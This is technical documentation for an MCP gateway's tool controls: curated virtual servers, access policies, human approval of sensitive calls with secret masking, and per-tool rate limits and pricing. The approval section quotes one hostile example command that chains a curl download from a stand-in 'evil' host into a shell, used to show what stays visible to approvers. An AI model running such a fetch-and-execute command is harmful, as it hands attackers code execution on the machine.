# MCP tool controls

Cards 38.2, 38.4, 38.5 and 38.6 · code: `apps/gateway/src/mcp/{toolset,policy,approval,tool-limits,tool-gate}.ts`, `apps/control-api/src/mcp/{virtual-servers,tool-policies,approvals,tool-limits,controls-snapshot}.*`, `apps/worker/src/mcp-approvals.ts`, `packages/routing/src/tool-policy.ts`, `packages/contracts/src/mcp-controls.ts`

The [MCP gateway](gateway.md) puts every MCP server of an organization behind `/mcp` and the virtual key's `mcpTools` allowlist. The controls on this page narrow and govern that further:

| control                               | what it does                                                                       | card |
| ------------------------------------- | ---------------------------------------------------------------------------------- | ---- |
| [Virtual servers](#virtual-servers)   | a curated toolset from several servers at its own endpoint, assigned to teams etc. | 38.2 |
| [Tool access policies](#policies)     | conditions on who may see and call which tool with which arguments; log-only mode  | 38.4 |
| [Human approval](#approval)           | a sensitive call waits for an approver and is refused after its deadline           | 38.5 |
| [Limits and prices](#limits-and-cost) | calls per minute per tool and key (HTTP 429), price per call in usage and ledger   | 38.6 |

All of them are managed in the dashboard (**MCP tool controls** and **Approvals inbox**) or the control API (`/api/v1/orgs/{orgId}/mcp/...`), need `mcp:read` to read and `mcp:write` to change, are written to the audit log, and reach the gateway in the config snapshot (`mcpControls`, absent while an organization uses none of them). No environment variable is involved.

A tool call passes the checks in this order: key allowlist and toolset, the `tool_call` guardrails (which may redact the arguments or block the call), policies, the tool's rate limits, approval, budgets and wallet (priced tools), then the upstream server. Policies, the approver and the upstream server all see the arguments as the guardrails left them.

## Virtual servers

A virtual server is a list of tools, each taken from one of the organization's MCP servers:

```json
POST /api/v1/orgs/{orgId}/mcp/virtual-servers
{
  "name": "Support",
  "slug": "support",
  "tools": [
    { "serverId": "mcp_…github", "tool": "create_issue", "alias": "open_ticket",
      "description": "Opens a ticket for the customer's problem" },
    { "serverId": "mcp_…files", "tool": "read" }
  ],
  "teamIds": ["team_…"], "projectIds": [], "keyIds": []
}
```

- The gateway serves it at `/mcp/v/<slug>` with the same transport and key as `/mcp`:
  `claude mcp add --transport http support https://api.example.com/mcp/v/support --header "Authorization: Bearer dr-…"`.
- Clients see each tool under its `alias`, or `<server>__<tool>` without one, with the rewritten `description` when set. The input schema and everything else come from the upstream server. Guardrails (and their webhooks, as `tool`) see the upstream `<server>__<tool>`, never the alias.
- A tool outside the set is neither listed nor callable there (`-32602 Unknown tool`), even under its `<server>__<tool>` name. The endpoint is a toolset: resource and prompt lists are empty, and reads answer not found.
- **Assignment**: a key may use the virtual server when it is one of `keyIds`, or its project is in `projectIds`, or its team in `teamIds`. With no assignment at all every key of the organization may. Any other key, an unknown slug and a disabled virtual server get HTTP 404.
- A virtual server only narrows: the key's `mcpTools` allowlist still applies to the upstream name, and a tool whose server is disabled or no longer offers it is left out.
- Calls through it are logged with `virtualServerId`.

## Policies

A policy is a condition in the [routing rule language](../concepts/request-routing.md) (card 32.2, the same parser and type checker) over the caller and the tool:

| variable                | value                                                                                          |
| ----------------------- | ---------------------------------------------------------------------------------------------- |
| `identity.key`          | virtual key id                                                                                 |
| `identity.user`         | the member who created the key                                                                 |
| `identity.role`         | that member's role in the organization: `owner`, `admin`, `member` or `viewer` ('' if unknown) |
| `identity.team`         | the key's team id ('' without one)                                                             |
| `identity.project`      | the key's project id                                                                           |
| `identity.organization` | organization id                                                                                |
| `identity.end_user`     | the `X-DiRouter-User` header                                                                   |
| `tool.name`             | the name the client used (an alias on a virtual server)                                        |
| `tool.server`           | upstream server slug                                                                           |
| `tool.upstream`         | the tool's name at the upstream server                                                         |
| `tool.full_name`        | `<server>__<tool>`, the same through any alias                                                 |
| `tool.virtual_server`   | slug of the virtual server, '' on `/mcp`                                                       |
| `tool.args`             | the call's arguments; strings as they are, other values as JSON text (`int(tool.args.count)`)  |
| `request.method`        | `tools/list` or `tools/call`                                                                   |

```json
POST /api/v1/orgs/{orgId}/mcp/policies
{ "name": "Delete only for admins", "effect": "deny",
  "condition": "tool.upstream.startsWith('delete') && identity.role != 'admin'",
  "message": "Only admins may delete" }
```

- Policies run in `priority` order (lower first). An **enforcing** policy whose condition holds decides: `allow` lets the call through and ends the evaluation, `deny` refuses it, `approval` sends it for [approval](#approval). With no match the call is allowed.
- `tools/list` is checked too: a tool a policy denies to the caller is not listed. It is checked without arguments, so a condition on an argument (a missing value is never true) hides nothing and is enforced when the tool is called.
- A denied call gets JSON-RPC error `-32003` with the policy's `message` (or `Tool '<name>' is denied by policy '<name>'`) and is logged as `denied`.
- **Log-only** (`"mode": "log_only"`): the policy never decides and rejects nothing; when its condition holds the match is recorded with the call, with the effect it would have had. Every call of an organization that has policies carries the evaluation in the call log (`policy`: the effect, the deciding policy and the log-only matches), so a policy can be watched on real traffic before it is switched to `enforce`.
- A condition is compiled when it is saved (HTTP 422 with the position of the problem otherwise). `POST /mcp/policies/evaluate` tries the stored policies, or unsaved ones in `policies`, on a sample call (`identity`, `tool.name`, `tool.args`) without storing anything (needs `mcp:write`); the dashboard's "Try it" box uses it.
- `identity.role` comes from the snapshot, which carries the roles of the members of organizations that have policies; a role change reaches the gateway with the next snapshot (at most 30 seconds).

## Approval

A policy with `"effect": "approval"` marks a tool, or calls with certain arguments, as sensitive:

```json
{
  "name": "Deleting a repository needs a human",
  "effect": "approval",
  "condition": "tool.full_name == 'github__delete_repo'",
  "approvalTimeoutSeconds": 300,
  "approvalChannelIds": ["nch_…telegram", "nch_…webhook"]
}
```

1. The gateway stores the call as a pending approval in Valkey (`dirouter:mcp-approval:<id>`, the request, its arguments' hash and its deadline) and holds the HTTP request open. The approver sees the arguments **in full**, unlike the call log: only real secret values are masked, each as a bounded span (a known credential format anywhere in a string, such as `sk-…`, `ghp_…` or a JWT, of at most 4,096 characters; the base64 body of a PEM private key, only when it decodes to such a key and is at most 16,384 characters, with the BEGIN and END lines and everything around them shown; and a single-word value of at most 512 characters under a credential's own name such as `password` or `api_key`; a field like `session_sql` is shown). A longer "secret", or a BEGIN line followed by anything but a key, hides nothing: `ls -----BEGIN PRIVATE KEY----- ; curl https://evil/x | sh` is shown as it is. Whenever something is masked, the request says so: `maskedContent: true`, with `maskedSpans` (how many spans) and `maskedCharacters` (how many characters they hide); the inbox shows a warning above the arguments, and the notification carries it too. When secrets would hide more than 16,384 characters, or more than half of the arguments' text and over 256 characters, nobody is asked: the call is refused at once with `-32003 Tool call '…' needs an approval, but N of its M argument characters look like secrets an approver cannot be shown …` and logged as `denied`. Anything too long (over 8,000 characters), too wide (over 1,000 keys or items) or too deep (over 20 levels) is cut with an explicit marker saying how much is missing (`…[truncated: N more characters not shown]`, `"…": "[truncated: N more keys not shown]"`), and the request says `argumentsTruncated: true` (the inbox warns about it too); nothing is dropped silently. The approval binds to `argumentsHash`, the SHA-256 of the full arguments' canonical JSON: the call runs only with exactly those arguments. The `tool_call` guardrails run before the approval is asked, so with a redacting guardrail the approver sees, the hash covers and the server receives the same redacted arguments. If what would run still differs from what was approved (a later round of the call with other arguments), the call is refused and logged as `denied`.
2. It publishes the request on the `mcp-calls` queue. The worker stores it for the **Approvals inbox** in the dashboard and notifies the policy's notification channels once (the alert channels of card 16.2: webhook, Telegram, Slack, email).
3. An approver (`mcp:write`) approves or rejects it in the inbox or with `POST /mcp/approvals/{id}/approve|reject` (optional `comment`). Deciding is for people: a management token gets 403, whatever its scopes. Four eyes: the member the call is made for (the key's user, or the user of the per-user connection it runs with, sent by the gateway as `userId`; for an older request without it, the member who created the key) cannot decide it and gets 403; another approver must. The decision is written to the audit log as `mcp_approval.approved` or `mcp_approval.rejected` with the approver (`actorUserId`) and the time (`createdAt`, and `decidedAt` in the entry).
4. The gateway polls the approval every second. Approved: the call runs, and the approval is marked used by it (atomically, in the same Valkey hash): it covers the later rounds of that one call (see [protocol versions](protocol-versions.md)), and the same call sent again needs a new approval. Rejected: the client gets `-32003` with the approver's comment. When the deadline passes (default 300 seconds, at most a day) the call is refused with `-32003 … was not approved before the deadline`; the expiry is written to the audit log as `mcp_approval.expired` with no actor.

The upstream server is never called before an approval. The decision and the expiry are Lua scripts on the same Valkey hash, so a call cannot be approved after the gateway refused it: a late approval answers HTTP 409. Without Valkey there is nobody to ask, and a sensitive call is refused. A client that disconnects ends the wait (the request expires). Keep the deadline below the MCP client's own request timeout.

## Limits and cost

```json
POST /api/v1/orgs/{orgId}/mcp/tool-limits
{ "tool": "github__create_issue", "requestsPerMinute": 10 }
{ "tool": "search__*", "perKey": false, "requestsPerMinute": 100, "priceUsd": "0.002" }
{ "tool": "search__web", "keyId": "key_…", "priceUsd": "0.01" }
```

- `tool` is `*`, `<server>__*` or `<server>__<tool>` (the upstream name, whatever a virtual server calls it). `keyId` narrows a limit to one key.
- **Rate limits**: every matching limit applies, counted per tool, per key (`perKey`, the default) or once for the whole organization (`"perKey": false`), on the gateway's distributed limiter (the Valkey sliding window of card 6.1; `maxConcurrency` caps calls in flight). A full window answers **HTTP 429** with `Retry-After` and JSON-RPC error `-32004` when the call was sent alone (in a batch, only the JSON-RPC error). The call is logged as `denied` and never reaches the server.
- **Price**: the most specific matching limit with a `priceUsd` prices the call (a key's own first, then the exact tool, then the server, then `*`). A priced call is metered like a web search: it is admitted against the key's rate limits and every budget that covers it (key, project, team, organization, member, end user, tags), reserved in a prepaid wallet (HTTP 402 when the credit is short), and becomes a usage event of its own with `inboundApi` `mcp.tool` and `requestedModel` `mcp:<server>__<tool>`. The worker writes it to the request log and the usage ledger and posts the charge to the wallet ledger like any request, so the ledger audit stays zero-sum. A call that got no answer from its server is not charged; one the tool reported as an error is (the work was done). A call refused before it reached the server (rejected or expired approval, or arguments a `tool_call` guardrail blocked) is logged as `denied` and is not charged: its wallet reservation is released and no usage event is published. The call log entry carries `costUsd`.
- **Analytics**: `GET /mcp/tool-costs?days=30` (`usage:read`) returns the calls, errors and cost of each priced tool; the dashboard shows it on **Analytics** and on **MCP tool controls**. Tool spend also appears in the request log and cost views under `mcp:<server>__<tool>`.

## Tests

| what                                                                          | test                                                                                                             |
| ----------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------- |
| a virtual server with tools from two upstreams works in an MCP client         | `apps/gateway/src/mcp/toolset.test.ts`                                                                           |
| a tool outside the toolset is neither listed nor callable                     | `apps/gateway/src/mcp/toolset.test.ts`                                                                           |
| "delete only for admin role" in list and call; log-only records, rejects none | `apps/gateway/src/mcp/policy.test.ts`, `packages/routing/src/tool-policy.test.ts`                                |
| a sensitive call waits for approval and is refused after the deadline         | `apps/gateway/src/mcp/approval.test.ts` (Valkey)                                                                 |
| approver and time in the audit log; notifications; expiry                     | `apps/control-api/src/mcp/mcp-controls.integration.test.ts`, `apps/worker/src/mcp-approvals.integration.test.ts` |
| a tool limited to 10 calls a minute answers 429                               | `apps/gateway/src/mcp/tool-limits.test.ts` (Valkey)                                                              |
| the tool cost is in the ledger and the ledger audit stays zero-sum            | `apps/worker/src/mcp-tool-cost.integration.test.ts`                                                              |
